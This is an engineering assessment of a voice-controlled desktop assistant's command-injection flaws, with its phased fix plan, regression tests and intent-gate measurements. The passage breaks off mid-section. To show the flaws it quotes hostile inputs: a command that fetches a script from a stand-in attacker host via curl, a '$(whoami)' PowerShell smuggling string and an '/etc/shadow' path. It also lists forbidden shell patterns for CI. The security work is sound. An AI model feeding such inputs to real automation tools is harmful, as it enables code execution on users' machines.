# Voice-Driven Desktop Automation — Assessment and Plan

**Date:** 2026-09-21 · **Code baseline:** `45b6ce8` · **Status:** assessment done, **no code changed**

This document explains, in plain language, what is wrong with Orion's voice-driven
PC control, what to build instead, and in what order.

- [1. The short version](#1-the-short-version)
- [2. What's broken](#2-whats-broken)
- [3. How it works today](#3-how-it-works-today)
- [4. What each platform can really do](#4-what-each-platform-can-really-do)
- [5. The full problem list](#5-the-full-problem-list)
- [6. What we're building](#6-what-were-building)
- [7. The plan](#7-the-plan)
- [8. How we'll know it works](#8-how-well-know-it-works)
- [9. Decisions I need from you](#9-decisions-i-need-from-you)
- [Appendix A — the proof](#appendix-a--the-proof)
- [Appendix B — where each claim comes from](#appendix-b--where-each-claim-comes-from)

---

## 1. The short version

**Orion's voice control doesn't work well because the part that decides *what to do* was never built.**

Instead of understanding commands, Orion uses a list of keyword matches. If your
sentence contains the word "calculator", it opens Calculator. If it starts with
"open ", it runs whatever follows as a program.

Three things follow from that:

1. **It's dangerous.** "open curl evil.com/thing.sh" actually runs `curl`. Proven, not
   guessed.
2. **It's incompetent.** "explain how a calculator works" opens Calculator and replies
   *"I have opened Calculator on your screen ready for your calculations."* Your question
   is never answered — Orion short-circuits the turn before the model ever sees it.
3. **It's blind.** Orion can't actually see your screen. On Mac and Linux it returns a
   hardcoded fake desktop. On Windows it lists real windows but makes up their positions
   and invents buttons that aren't there.

**The good news:** Orion already has a complete safety system — permission tiers,
confirmation popups, an audit log, a "don't trust content from the internet" firewall.
It's built, it's tested, and **it's not plugged into anything**. The fix is mostly
*connecting what's already there*, not writing new safety code.

**Where the work stands (2026-09-21):**

| Phase | What it does | State |
|---|---|---|
| 0 | Close the dangerous holes | **done** |
| 1 | Plug in the safety system | **done** |
| 2 | Understand commands (with semantic matching and tool calling) | **done** |
| 3 | Actually see the screen — Windows and Linux first | |
| 4 | Honest actions | |
| 5 | Trustworthy voice | |
| 6 | One place to see it all | |

**Phase 0, in one line:** Orion may now only launch the ten applications on its
allowlist, `desktop_execute_plan` and the browser read commands sit behind the actions
switch, no shell is involved in any OS call, PowerShell and `SendKeys` injection are
closed, and CI now insists that every one of the 86 commands is either gated or
explained.

---

## 2. What's broken

I wrote 8 test programs and ran them against Orion's real code. **All 8 reproduced the
bug they were testing.** Full code and output are in [Appendix A](#appendix-a--the-proof).

### Bug 1 — You can run any program just by asking

Ask Orion to "open" something, and it runs it as a program — with arguments.

- "open notepad" → opens Notepad. Fine.
- "open curl http://example.com/x.sh" → **runs curl**.

On Linux this is `Command::new(program).args(args)` with your words plugged straight in.
On Windows it's `cmd /C start "" <your words>`, which re-reads your words as a command
line.

The only protection is a **35-character limit**. Not an allowlist. Not a check.

*Proof: tests 1, 2 and 4 — a file was created by the payload, every time.*

### Bug 2 — The safety system isn't connected to anything

`src-tauri/src/broker/` is 1,629 lines of the best-written code in the project. It has:

- five permission levels (read → reversible → destructive → system → never-allowed)
- a firewall separating what you typed from what a document or web page said
- confirmation popups with single-use, time-limited tickets
- a tamper-proof log of everything that happened
- safe path handling that can't escape the workspace

And `CapabilityBroker::evaluate` — the function that ties it all together — has **zero
call sites in the running app**. Nothing you do reaches the OS through it.

Worse, the confirmation popup's "execute" button doesn't execute anything. It returns a
text description of what *would* happen. So the "are you sure?" flow is a dead end.

*Proof: code search across the whole backend.*

### Bug 3 — One door was left unlocked

There are 8 commands that control the desktop. Seven check Orion's master
"actions on/off" switch. One doesn't:

**`desktop_execute_plan`** — run a list of desktop steps (launch, type, click, hotkey,
close). It doesn't check the switch. So with actions turned **off**, it still runs.

*Proof: automated scan of every command body.*

### Bug 4 — Orion acts on any sentence that mentions an app

There's no understanding of intent, just keyword matching. The word "calculator" alone
is enough — no verb required.

Ask "explain how a calculator works" and you get:

> I have opened **Calculator** on your screen ready for your calculations.

Calculator opens. Your question is never asked. Of 10 ordinary sentences I tested, **6
triggered a desktop action**.

*Proof: tests 3 and 8.*

### Bug 5 — Orion can't actually see your screen

| Platform | What it really does |
|---|---|
| **Windows** | Lists real open windows. But **makes up** their positions (a formula: `100 + i*30`), and **invents** a small fake control tree. Only Notepad and Calculator get fake buttons. |
| **macOS** | Returns a hardcoded fake desktop — the same three fake windows, every single time, on every Mac. |
| **Linux** | Same hardcoded fake desktop. |

So clicking "the Save button" clicks a made-up coordinate. Typing goes to a window
Orion *guessed* was focused (it guesses by list order, not by what's actually in front).

*Proof: code inspection; test 5 confirms an unknown button silently clicks `[200, 200]`.*

---

## 3. How it works today

```
you speak
   ↓
microphone captures audio
   ↓
voice activity detector says "someone is talking"  ← this is the only trigger
   ↓
Whisper transcribes it  →  plain text, no confidence score
   ↓
the same text box as typed input  ← voice and typing are identical from here on
   ↓
keyword matcher decides "is this a command?"
   ↓  yes
runs the command directly on the OS
   ↓
returns a canned answer and ends the turn  ← the AI model never sees your message
```

Four things to notice:

**The voice trigger is just noise detection.** There's no wake word ("Hey Orion"). Any
conversation in the room gets picked up, transcribed, and treated as an instruction.

**There's no confidence anywhere.** Whisper tells you how sure it is — Orion throws that
away. So a misheard word is indistinguishable from a correctly heard one.

**Voice and typing are treated identically.** The one flag that marks a message as
"voice" only controls whether Orion reads the reply aloud. Nothing else changes. So
voice gets no extra safety check — and no extra credit either.

**The keyword matcher guesses.** It can't tell a command from a question, so it guesses
based on which words appear.

---

## 4. What each platform can really do

This is the honest table. The current docs imply all three platforms work equally.

| | **Windows** | **macOS** | **Linux** |
|---|---|---|---|
| **See open windows** | Real list | Fake | Fake |
| **See window positions** | Made up | Fake | Fake |
| **See buttons/controls** | Invented | Fake | Fake |
| **Open an app** | Works | Works | Works — or runs anything |
| **Move mouse** | Works | **Does nothing** | **Does nothing** |
| **Type text** | Broken (see below) | **Does nothing** | **Does nothing** |
| **Press keys** | Works | **Does nothing** | **Does nothing** |
| **Close a window** | Works | **Does nothing** | Kills by text match |

**The mouse, typing and hotkey rows on Mac and Linux do nothing because they all call
`xdotool`** — an X11 Linux tool that doesn't exist on macOS and isn't installed on Linux
either. Orion isn't declared as depending on it anywhere.

And when `xdotool` isn't there, Orion **discards the error and reports success**. So you
get "Successfully typed 12 characters into active window" and nothing happened.

**Windows typing is broken too.** Two separate bugs:

- `+ ^ % ~ ( )` aren't escaped, so typing `1+1` sends Shift+1 then 1 → you get `11`.
- Text is pasted into a PowerShell command. `$(...)` still works as PowerShell, so typing
  `$(whoami)` *runs* it instead of typing it.

**Also worth knowing:** the "sandboxed browser" feature isn't a browser. It does an HTTP
request and scrapes the HTML into a fake accessibility tree. It never launches a
browser, never connects to Chrome's DevTools protocol, has no domain allowlist, and
creates none of the isolated profile the security doc promises.

---

## 5. The full problem list

Grouped by which layer needs fixing, so the right person touches the right thing.

**Phase 0 closed six of these.** They are marked below. The rest are Phase 1–6 work.

### Safety and permissions

| Problem | Plain version | Proof | Fixed? |
|---|---|---|---|
| Arbitrary program execution | "open *anything*" runs it | test 1, 2, 4 | **fixed — allowlist** |
| `desktop_execute_plan` unguarded | Actions-off doesn't stop it | code | **fixed — gated** |
| Broker never called | Safety system is dead code | code |
| Confirmed tickets don't execute | The "yes" button does nothing | code |
| PowerShell injection | `'` and `$(...)` break out of the command | code | **fixed — escaped** |
| `pkill -f` on Linux | "close X" kills every process whose command line contains X | test 6 | **fixed — exact-title match** |
| Wrong permission levels | Launching an app is marked "destructive"; it's really "run a program" | code |
| Missing action types | "focus a window" and "close a window" have no permission level at all | code |
| Audit log lies | Every action is recorded as "allowed" *before* it runs, even if it fails | code |
| Internet firewall unused | The "don't trust web pages" firewall is never checked | code |

### Voice

| Problem | Plain version | Proof | Fixed? |
|---|---|---|---|
| No wake word | Room noise becomes a command | code |
| No speaker check | Can't tell you from the TV | code |
| No confidence | A misheard word acts exactly like a typed one | code |
| No alternatives | Can't pick between "calculator" and "calculation" | code |
| Voice = typing | No extra check for spoken commands | code |
| Two speech engines | Whisper and the browser's recognizer behave differently but look identical downstream | code |

### Understanding commands

| Problem | Plain version | Proof | Fixed? |
|---|---|---|---|
| Keyword matching, not intent | Words, not meaning | code |
| Questions get hijacked | Your question is never answered | test 3, 8 |
| Length cap is the only guard | Not an allowlist | test 4 |
| Text to type found by marker words | "write down the notes and close it" types the whole tail | code |
| Arithmetic ignores order | `10 + 5 * 2` → **10** | test 7 |
| No multi-step plans | Can't say "and then also…" | code |
| No check-then-act | Never verifies anything worked | code |

### Seeing the screen

| Problem | Plain version | Proof | Fixed? |
|---|---|---|---|
| Fake trees everywhere | Buttons are invented | code |
| Fake positions | Clicks land on a formula, not a control | code |
| Guessed active window | Uses list order, not what's in front | code |
| Unknown button → click `[200,200]` | No "not found" error | test 5 |
| Unstable references | Numbered by list position; open another window and they all shift | code |

### Doing things

| Problem | Plain version | Proof | Fixed? |
|---|---|---|---|
| "Success" means "we tried" | Reports done whether or not it worked | code |
| Fixed sleeps | Waits 300 ms, hopes the app is ready | code |
| Mac/Linux actions no-op silently | Reports success, does nothing | code | **partly fixed — now reports failure; still do not work (Phase 3/4)** |
| `xdotool` undeclared | Not installed, not documented, not depended on | code | **partly fixed — now detected and reported; still not a dependency (Phase 3)** |
| `SendKeys` escaping incomplete | `1+1` becomes `11` | code |
| Typing has no target | Types into whatever happens to be focused | code |

### Platforms

| Problem | Plain version | Proof | Fixed? |
|---|---|---|---|
| Support claims are fiction | Only Windows can open apps; nobody can really see | above |
| No platform layer | `cfg(target_os)` blocks inside one function | code |
| macOS is a copy of Linux | macOS runs Linux-only tools | code |
| Wayland unsupported | Every interaction fails on modern Linux | code |

### Product

| Problem | Plain version | Proof | Fixed? |
|---|---|---|---|
| Two disconnected surfaces | Manual panel and voice share nothing | code |
| No confirmation UI | The system can build a prompt; nothing displays it | code |
| Nothing says what happened | Voice actions are invisible | code |
| No history or undo | Can't see or reverse what Orion did | code |

### Testing

| Problem | Plain version | Proof | Fixed? |
|---|---|---|---|
| Green CI, live bugs | 640 Rust tests + 147 JS tests passed while all 8 bugs were live | — |
| Nothing tests real behaviour | Only pure functions are tested; the driver has zero tests | code |
| Can't test a desktop in CI | No display, no way to check effects | — |
| Gate list is hand-written | That's how Bug 3 slipped through | code | **fixed — now a partition over all 86 commands** |

---

## 6. What we're building

### The shape of it

```
you speak or type
   ↓
┌─────────────────────────────────┐
│ Voice gate                      │  wake word or push-to-talk
│ + confidence + speaker          │  → no gate, no command
└──────────────┬──────────────────┘
               ↓
┌─────────────────────────────────┐
│ Understand the command          │  → Intent { verb, target, args }
│ (real intent, not keywords)     │     confidence, source
└──────────────┬──────────────────┘
               ↓
┌─────────────────────────────────┐
│ Permission check                │  ← THIS IS THE EXISTING BROKER
│ 1. Is this from you?            │     (just needs plugging in)
│ 2. What level is this?          │
│ 3. Is this target allowed?      │
│ 4. Needs your confirmation?     │
│ 5. Log it                        │
└──────────────┬──────────────────┘
               ↓
      allowed    needs confirmation    refused
         ↓            ↓                  ↓
      do it      wait for you      say why not
                     ↓
                 you confirm
                     ↓
              do it — exactly once
               ↓
┌─────────────────────────────────┐
│ Platform layer                  │  one interface,
│ Windows / macOS / Linux         │  three real implementations
└──────────────┬──────────────────┘
               ↓
┌─────────────────────────────────┐
│ Check it actually happened      │  "launched" = the window exists
└──────────────┬──────────────────┘
               ↓
        report back + log it
```

### The rules that matter

**One gate.** Every action, from every source — typed, spoken, clicked, automatic —
goes through the same permission check. That check already exists.

**Confirmation happens exactly once.** Currently confirming a ticket does nothing.
The fix: a ticket can be claimed once and only once, and claiming it is what triggers
the action. A second click on "yes" does nothing and says so.

**Permission levels get corrected.** Some current levels are wrong:

| Action | Now | Should be | Why |
|---|---|---|---|
| Open an app (from the allowlist) | destructive | reversible | You can just close it again |
| Open an app (NOT in the allowlist) | — | **never allowed** | It's really "run a program" |
| Type into a window | destructive | destructive + extra care | Could be a password field |
| Focus a window | *(doesn't exist)* | reversible | — |
| Close a window | *(doesn't exist)* | destructive | Might lose unsaved work |
| Browser page fetch | read-only | **system** | It's a network request |
| Browser snapshot | read-only | **system** | Also a network request |

**Voice gets extra checks, not different permissions.** Same rules, higher bar:

- Spoken commands can **never** do a destructive thing without asking first.
- If Orion isn't confident what you said, it **asks** instead of acting.
- Without a wake word or push-to-talk, the microphone **doesn't record at all**.
- Every spoken action is announced before and after, with how sure Orion was.

**The app tells the truth.** If a platform can't see the screen, Orion says so *before*
you ask it to act — not after, by silently clicking nothing.

---

## 7. The plan

Each phase stands on its own and has its own done-condition.

### Phase 0 — Close the holes *(✅ done 2026-09-21)*

**What it was**

- Lock `desktop_execute_plan` behind the actions switch.
- Lock `browser_snapshot`, and stop `browser_status` making a network request.
- Replace the "any app" launcher with a real allowlist. Anything not on the list is
  **refused with a reason**.
- Stop `cmd /C` and `pkill -f`.
- Fix the six false claims in the security and state docs.
- Generate the list of gated commands instead of hand-writing it.

**What changed**

| Change | Where |
|---|---|
| New **allowlist** of 10 applications, with aliases, a refusal message that names what *is* available, and a `PATH` lookup that does not shell out to `which` | `src-tauri/src/automation/apps.rs` (new) |
| `launch_app` now resolves through the allowlist and refuses everything else. **No shell on any platform** — Windows spawns the executable directly, Linux resolves on `PATH`, macOS uses `open -a` | `automation/driver.rs` |
| The generic "open *X*" branch refuses anything off the allowlist, and refuses web addresses separately. A refusal says `executed: false` instead of pretending it opened something | `automation/mod.rs` |
| `cmd /C start "" <target>` → direct spawn. `pkill -f <target>` → `wmctrl -c` / `xdotool` exact-title match, or an honest error when neither is installed | `automation/driver.rs` |
| PowerShell injection closed: single quotes doubled for single-quoted literals, `$` escaped for double-quoted literals, so `$(...)` is typed instead of executed | `automation/driver.rs` |
| `SendKeys` metacharacters (`+ ^ % ~ ( ) [ ]`) escaped, so `1+1` types as `1+1` and not `11` | `automation/driver.rs` |
| Hotkeys validated against a list of known key names, and failures reported instead of discarded | `automation/driver.rs` |
| `desktop_execute_plan`, `browser_snapshot` and `desktop_snapshot` now sit behind the action opt-in | `src-tauri/src/lib.rs` |
| `browser_status` no longer re-navigates — it reads Orion's own state, so opening the browser panel no longer sends a request | `browser/driver.rs`, `browser/mod.rs` |
| Launch and close failures now produce an honest "I tried and could not" instead of a swallowed error and a false success | `automation/mod.rs` |
| The CI gate check is now a **partition**: every one of the 86 registered commands must either be gated or be listed in `DOES_NOT_ACT` with a reason. A new command that is neither fails the suite | `scripts/test-suite.mjs` |
| The six false documentation claims were corrected | `SECURITY.md`, `PROJECT-STATE.md`, `ARCHITECTURE.md` |

**Proof it works**

The partition check was verified against the bug it was written for: removing the gate
from `desktop_execute_plan` makes the suite fail with two named errors, and restoring
it makes the suite pass. That is the bug that previously passed CI.

**Done when** — all met:

- [x] The PoC tests 1, 2 and 4 now fail against the tree (they are permanent
      regression tests, inverted).
- [x] No command path reaches `Command::new` with unsanitised user text.
- [x] The gated-command list is generated, not hand-written; CI fails if a command is
      missing from it.
- [x] Every `SECURITY.md` / `PROJECT-STATE.md` claim is either true or removed.

**Still open from Phase 0** — these need a machine with a display and are Phase 3/4
work, not Phase 0 omissions:

- The Windows and Linux *actuation* paths are only exercised on Linux here. The
  escaping rules are unit-tested; the end-to-end behaviour is not yet observed on
  either platform.
- The macOS branch is unreachable on this machine and remains unverified. It is
  deferred under the platform decision, not claimed as working.


### Phase 1 — Plug in the safety system *(✅ done 2026-09-21)*

**What it was**

- Add the two missing action types (focus, close) and one for multi-step plans.
- Fix the permission levels.
- Make confirmations actually run the action, exactly once.
- Route all 8 desktop commands and the voice path through the permission check.
- Fix the audit log so it records what actually happened.

**What changed**

| Change | Where |
|---|---|
| The broker learned the capabilities it could not describe before: `DesktopFocusWindow`, `DesktopCloseWindow`, `DesktopWait`, and `DesktopPlan` (a typed list of steps) | `broker/tier.rs` |
| The permission levels were corrected: launching and focusing an app are **T1** (reversible), closing a window is **T2** (destructive), and browser navigate and snapshot are **T3** (they make a network request) | `broker/tier.rs` |
| A plan is priced as its **worst** step, and the confirmation prompt names **every** step, so a destructive step cannot hide behind a harmless one | `broker/tier.rs` |
| A ticket has a real life: `Pending → Claimed → Executed`, plus `Rejected` and `Expired`. The move to `Claimed` happens under the ticket lock, so a ticket can be claimed **once** | `broker/mod.rs` |
| `confirm_ticket` — which removed the ticket and returned a description of an action **without running it** — is gone. `claim_ticket` returns the action, and the command runs it | `broker/mod.rs`, `lib.rs` |
| One **executor** runs every approved capability. Nothing else may touch the desktop or the network. It re-checks the allowlist, so no route into it can bypass the list | `src-tauri/src/executor.rs` (new) |
| All 8 desktop commands, the browser commands, `web_search`, `browse_and_summarize` and the spoken desktop path now ask the broker first | `lib.rs` |
| The spoken desktop path **plans** instead of acting. It produces a list of steps, the broker prices that list, and the executor runs it. A spoken "close my window" now asks first | `automation/plan.rs` (new) |
| The audit table mismatch is fixed. The code wrote to `audit_log`; the schema only ever created `broker_audit_log`. Every write failed silently, so **nothing** was recorded — and the row was written *before* the action, so a failure was recorded as a success | `db.rs`, `lib.rs` |
| There is now **one** audit table. A test pins that `audit_log` does not exist and that the real one is writable | `db.rs` |
| A decision is never recorded into a discarded result. If the decision cannot be written, the action does not run. The *outcome* of an action is written after the action ran | `broker/mod.rs` |
| The frontend shows what the broker wants to do, in plain words, and asks. Allow once, or deny | `src/ActionConfirmation.jsx` (new) |
| The prompt is wired into the desktop panel, the browser panel and the chat. The chat raises it over `chat://confirmation` | `App.jsx`, `DesktopAutomationStudio.jsx`, `BrowserStudio.jsx` |
| A confirmed navigation leaves the page in a cache, so the browser panel can show it without making a second request | `browser/mod.rs`, `lib.rs` |

**Proof it works**

- `a_ticket_can_be_claimed_exactly_once` — the second confirmation is refused.
- `a_confirmed_action_runs_exactly_once` — the whole path, from the ticket to the
  executor to the audit trail, and the action cannot run twice.
- `there_is_exactly_one_audit_table_and_it_is_the_one_that_exists` — the schema
  defect cannot come back.
- The JavaScript suite checks, per command, that nothing reaches the browser or the
  desktop without going through the broker.

**Done when** — all met:

- [x] A destructive action asks first.
- [x] Confirming runs it once.
- [x] Confirming twice does nothing.
- [x] The log is accurate: it records the decision *and* the outcome, and a failure
      is recorded as a failure.
- [x] All 8 desktop commands, the browser commands and the spoken path go through
      one authorisation point.

**Still open from Phase 1**

- The confirmation prompt is a panel. The voice flow still needs to *ask out loud*
  and listen for the answer — that is Phase 5.
- The spoken path still matches keywords to work out what is wanted. It now asks
  before it acts, but it still guesses. That is Phase 2.

### Phase 2 — Make Orion understand commands

- Build a real intent step that produces a structured command, not a guess.
- Use the local model for anything ambiguous — but if it's unsure or unavailable, treat
  the message as normal chat. **Never fall through to acting on a guess.**
- Find targets properly (which app, which file, which window).
- Fix the arithmetic.

**Done when:** the 10 benign sentences cause zero actions; "explain how a calculator
works" gets answered by the model; `10 + 5 * 2` = 20.

**State: done.** See §11 for what was built and what was measured.

---

## 8. How we'll know it works

The 8 proof-of-concept tests become permanent tests that **fail on today's code**.

| # | Test | Asserts | Phase | State |
|---|---|---|---|---|
| 1 | `arbitrary_program_is_never_executed` | "open touch …" is refused, no file appears | 0 | done |
| 2 | `chat_path_cannot_execute_a_payload` | A payload in a normal sentence does nothing | 0 | done |
| 3 | `benign_mentions_are_not_actions` | The 10 ordinary sentences cause zero actions | 2 | done |
| 4 | `unknown_app_is_refused_with_a_reason` | The allowlist replaces the length cap | 0 | done |
| 5 | `unknown_element_ref_is_an_error` | No `[200, 200]` fallback | 3 | |
| 6 | `close_does_not_pattern_kill` | Closing "x" doesn't kill unrelated processes | 4 | |
| 7 | `arithmetic_respects_precedence` | `10 + 5 * 2` → 20 | 2 | done |
| 8 | `a_question_is_never_hijacked` | "explain how a calculator works" reaches the model | 2 | done |

Tests 1, 2 and 4 live in `src-tauri/src/automation/mod.rs` as
`mod phase0_regression`, inverted from the proof-of-concept code in Appendix A.
Tests 3, 7 and 8 live in `src-tauri/src/intent/` — the deterministic part in
`intent/decide.rs`, the arithmetic in `automation/math.rs`, and the live
sweep against a real model in `src-tauri/tests/phase2_intent.rs`. The
remaining tests are added as their phases land.

**Plus new checks for the new work:**

**Permissions**
- Actions off → every desktop action refused, including multi-step plans.
- Destructive action → asks first; confirming runs it once; confirming twice does nothing.
- Never confirmed → nothing happens.
- Blocked action → refused and logged.
- Content from a web page or document → refused.

**Voice**
- Mic open, no wake word, someone talking → nothing happens.
- Unclear sentence → asks, doesn't act.
- Spoken destructive command → always confirms.
- Typed vs spoken → same record apart from the source.

**Per platform**
- Windows: real window tree; typing `1+1` gives `1+1`; typing `$(whoami)` gives those
  characters.
- Linux/macOS: missing tool → honest error, not fake success.
- Anywhere: two different desktops give two different snapshots.

**How we'll test it:** every platform implements the same interface, so the same tests
run headless in CI against a fake desktop, and on a real machine against the real
thing. CI also gets a check that fails if `cmd /C`, `sh -c`, `pkill -f`, or a
user-supplied string inside a shell command ever reappears in the code.

**Existing gates must stay green:** formatting, clippy with `-D warnings`, 640 Rust
tests, 147 JS tests, lint, IPC contract, frontend build, dependency audit.

---

## 9. Decisions

### Confirmed by the product owner — 2026-09-21

| # | Decision | Outcome |
|---|---|---|
| **1** | **Wake word, or push-to-talk?** | **Push-to-talk first.** A wake word is a separate, later project. |
| **2** | **Which platforms?** | **Windows and Linux first.** macOS is added only if it turns out to be straightforward; it is not promised. |
| **3** | **Does a spoken destructive command need confirmation?** | **Yes — always**, from any source. |
| **4** | **Are multi-step commands allowed?** | **Yes**, but every step is checked and approved separately. |
| **5** | **Should desktop control have its own on/off switch?** | **Yes** — separate from "allow web search". |
| **6** | **What's good enough?** | Right action ≥ 95% on a fixed command list, and **zero** wrong actions on ordinary sentences. |

### Additional capabilities added to the plan

| # | Requirement | Where it lands | Notes |
|---|---|---|---|
| **A** | **"Open the browser and search for X" should work.** | Phase 2 (intent) + Phase 3 (a real browser) | Today the "browser" is an HTTP scrape that launches nothing, so there is no browser to open and no search box to type into. Both halves have to be built: a genuine browser process, and an intent that maps "open the browser and search for X" onto *launch browser* → *navigate to the search URL*. The search itself should go to a URL, not be typed into a page — no keystrokes, no screen scraping. |
| **B** | **Semantic matching, not just keywords.** | Phase 2 | The embedding model is already in the tree (`rag/embed.rs`, `bge-small-en-v1.5`). Intent matching should use it, so "let me jot something down" resolves to the notes intent without a keyword rule. Embedding similarity decides *whether* something is a command; the model then fills in the slots. A confidence floor below which nothing happens is part of this. |
| **C** | **Tool calling for capabilities.** | Phase 1 + Phase 2 | The model should be able to emit a structured tool call for a capability, the same way it will emit an `Intent`. That call goes through the permission check like every other action. This is the shape Phase 1's `ActionKind` machinery is already built for — the model produces a typed value, the broker decides. |

---

## 10. Platform commitment

The platform decision (**Windows and Linux first**) changes what the tree looks like in
Phase 3. Rather than three half-implementations, the plan is:

| Platform | Phase 3 scope | Backend |
|---|---|---|
| **Windows** | Full — real tree, real geometry, real actions | UI Automation (UI Automation clients) |
| **Linux** | Full — real tree via AT-SPI; synthetic input via `xdotool`, which becomes a **declared, detected** dependency | AT-SPI over `zbus` |
| **macOS** | **Deferred.** The backend trait exists, so it can be added without touching the rest. Until then Orion reports honestly that it cannot see the screen on macOS. | AX API (later) |

"Deferred" is the honest word, not "supported". The macOS branch of the current driver
is a copy of the Linux one and calls `xdotool`, which cannot exist on macOS — so it
never worked and nothing is lost by not pretending otherwise.


---

## 11. Phase 2 — what was built, and what was measured

This section was added when Phase 2 landed. It is the honest record: what
the code does, what the numbers are, and what was *not* proven.

The run-by-run record of the gates and the live acceptance results is in
[`PHASE-2-VERIFICATION.md`](PHASE-2-VERIFICATION.md).

### 11.1 The intent step

The keyword matcher is gone. `src-tauri/src/automation/plan.rs` was deleted,
and in its place is `src-tauri/src/intent/`.

A message now goes through four layers. Each layer can only **stop** an
action, never start one:

```text
  message
    ↓
  1. VETO     conversation shape?        → chat      (no model, no I/O)
    ↓
  2. GATE     near a command, not a
              conversation?               → chat      (embeddings)
    ↓
  3. RESOLVE  the model fills the slots   → chat      (model, confidence floor)
    ↓
  4. CAPABILITY  allowlist, known folders → steps | answer | refusal
    ↓
  5. BROKER   may it run?                 → run | ask | refuse
```

**Veto** (`intent/veto.rs`). A sentence that ends in a question mark, or
begins with a word that asks for information — *explain, what, why, how,
who, can you, tell me about, summarize* — or that is talking about code
(*my code, my function, the bug in*) is conversation. It never reaches the
model, and nothing on the computer happens.

It also catches **statements**. A sentence that begins with an article, a
pronoun or a preposition is saying something, not asking for something to
be done: *the weather in Tokyo is nice today*, *my keyboard shortcuts keep
getting stuck*, *the meeting was moved to Thursday*. The rule is
grammatical, not topical — it does not know what a calculator is; it knows
that a sentence cannot be an instruction if it begins with "the". And it
can only ever answer "this is conversation", so a sentence it gets wrong
costs the user an action and nothing else.

That rule was added because the model could not be trusted to make this
distinction. Asked about *the weather in Tokyo is nice today*, the 1.5B
model returned `search_web` with a confidence of 0.9; for *my keyboard
shortcuts keep getting stuck* it returned `type_text`. A confidence of 0.9
on a remark about the weather is exactly the kind of confident wrong
answer the whole step exists to prevent, and a prompt instruction does not
stop it — a deterministic rule does.

**Gate** (`intent/gate.rs`). The embedding model embeds the sentence, the
command examples and the conversation examples, and compares. See §11.2 —
the comparison is contrastive, and that was not the first design.

**Resolve** (`intent/resolve.rs`). The model is offered a typed tool,
`orion_intent`, whose schema is generated from the capability list, so it
cannot name a capability Orion does not have. It answers with a tool call:
the capability, the slots, and a confidence. Below the confidence floor
(0.7), above a floor the gate did not clear, naming a capability that does
not exist, or answering with prose instead of a call — all of them mean
**chat**. If the model is not running at all, the answer is chat too. There
is no keyword fallback, because the keyword matcher is the thing this phase
replaces.

**Capability** (`intent/capability.rs`). A capability becomes concrete
steps. The application allowlist is enforced here *and* again in the
executor. A folder is not a path: the words are matched against a fixed
list of well-known folders (`automation/folders.rs`) and the path comes from
the operating system, so "open /etc/shadow" is not a thing that can be
asked for.

**Broker.** Unchanged from Phase 1, and still the only authorisation
point. The intent step never reaches the operating system — there is a
test that says so in both the Rust suite and the JavaScript contract suite.

### 11.2 The gate: a floor that did not work, and what replaced it

The first design asked a single question: *is the sentence close enough to
a command example?* and used an absolute similarity floor.

It does not work. Measured against the real `bge-small-en-v1.5` model:

```text
  "explain how a calculator works"   launch_app = 0.763
  "open the file manager"            launch_app = 0.840
```

Every sentence in the assessment scored between 0.65 and 0.86 against the
command examples — ordinary sentences included, because they talk about
the same things. There is no threshold between 0.763 and 0.840.

So the gate compares the sentence with **both** corpora and asks which one
it is closer to. Measured on held-out sentences — none of the ten
assessment sentences appearing word for word in either corpus:

```text
  kind      sentence                            command  conversation   margin
  ordinary  explain how a calculator works        0.662        0.700    -0.038
  ordinary  the calc function in my code is wrong 0.659        0.837    -0.178
  ordinary  show me the documents                 0.700        0.713    -0.014
  ordinary  what is a file manager used for       0.701        0.773    -0.071
  ordinary  tell me about the terminal in Linux   0.691        0.828    -0.137
  ordinary  can you explain what a file explorer does 0.749      0.900    -0.152
  ordinary  summarize the downloads folder contents 0.713       0.890    -0.177
  ordinary  the weather in Tokyo is nice today     0.695        0.707    -0.012
  ordinary  my keyboard shortcuts keep getting stuck 0.662       0.922    -0.260
  ordinary  the meeting was moved to Thursday       0.593        0.628    -0.036
  command   open the file manager                 0.845        0.719    +0.126
  command   write down the meeting notes          0.750        0.684    +0.067
  command   open downloads                        0.805        0.672    +0.133
```

The worst ordinary sentence scores −0.012 and the weakest real command
+0.067, so the floor sits at **+0.02**, in the gap.
`scripts/measure-intent-gate.py` reproduces the measurement, and
`scripts/measure-intent-gate.py --held-out` runs it against the held-out
corpora.

The corpus is embedded once and cached, because it never changes and
embedding sixty-seven phrases on every message would be seconds of waste.

#### The conversation corpus has to hold every shape

The first version of the conversation corpus held questions and nothing
else. The measurement showed what that cost, and it is worth recording,
because it is the kind of mistake a measurement catches and a review does
not:

```text
  ordinary  the weather in Tokyo is nice today     0.701        0.581    +0.120
```

The sentence was ordinary talk, and it scored *closer to the command
examples* than to any conversation example — in the middle of the command
range. The corpus had never seen a statement, so it could not recognise
one. Adding statements to the corpus — sentences that begin with an
article, a pronoun or a preposition — moved the same sentence to
**−0.299**.

The corpus teaches a *shape*, and a corpus of one shape cannot recognise
any other. The subjects in the corpus are deliberately different from the
sentences the gate is measured against: the corpus teaches the shape, not
the words.

#### The gate is not the only line

Two of the ten ordinary sentences still score above the margin floor
against the *production* corpus — *show me the documents* at +0.082 and
*explain how a calculator works* at +0.063. Both are caught before the
gate, by the veto, which recognises a request for information by its shape
rather than by its vocabulary. That is why the layers run in that order,
and why the veto is not optional.

#### The measurement reads the production corpus

`scripts/measure-intent-gate.py` used to carry its own copy of the
example corpora. The copy drifted away from the one in
`src-tauri/src/intent/exemplars.rs`, and a green measurement could
describe a corpus the product no longer used. The script now parses the
phrases straight out of the Rust source, so the measurement and the
product cannot disagree.

### 11.3 The arithmetic

`automation/math.rs` is a recursive-descent parser: `*` and `/` bind
tighter than `+` and `-`, subtraction is left-associative, and parentheses
are honoured. `10 + 5 * 2` is 20. `100 - 20 - 5` is 75. `2 * 3 + 4` is 10.

The old evaluator found the *first* operator in the string and multiplied
out the numbers either side of it, so `10 + 5 * 2` was 10 and
`100 - 20 - 5` was 80 — and it reported the wrong step as the working.

Two rules were added on top:

* **A bare expression only.** `evaluate` refuses a sentence. "what is
  2 + 2" is a question, and quietly dropping the words to get at the
  arithmetic would answer the wrong thing.
* **Words are operators.** "45 times 128" is the same request as
  "45 * 128", so `extract` finds the expression inside a phrase.

### 11.4 Three jobs, kept apart

The model was doing three jobs at once, and it was doing the third one
badly.

1. *Should anything happen?* — the gate's job, with the veto in front of
   it.
2. *What does the user want?* — the model's job.
3. *Which concrete thing is that?* — the allowlist's job.

Job three is where it went wrong. The model has to say whether "open the
file manager" means opening an application or opening a folder, and the
1.5B model got it wrong both ways: `open_folder` for *file manager*,
`launch_app` for *downloads*. The first one was worse than wrong — it was
a **refusal**, because "file manager" is not a folder:

```text
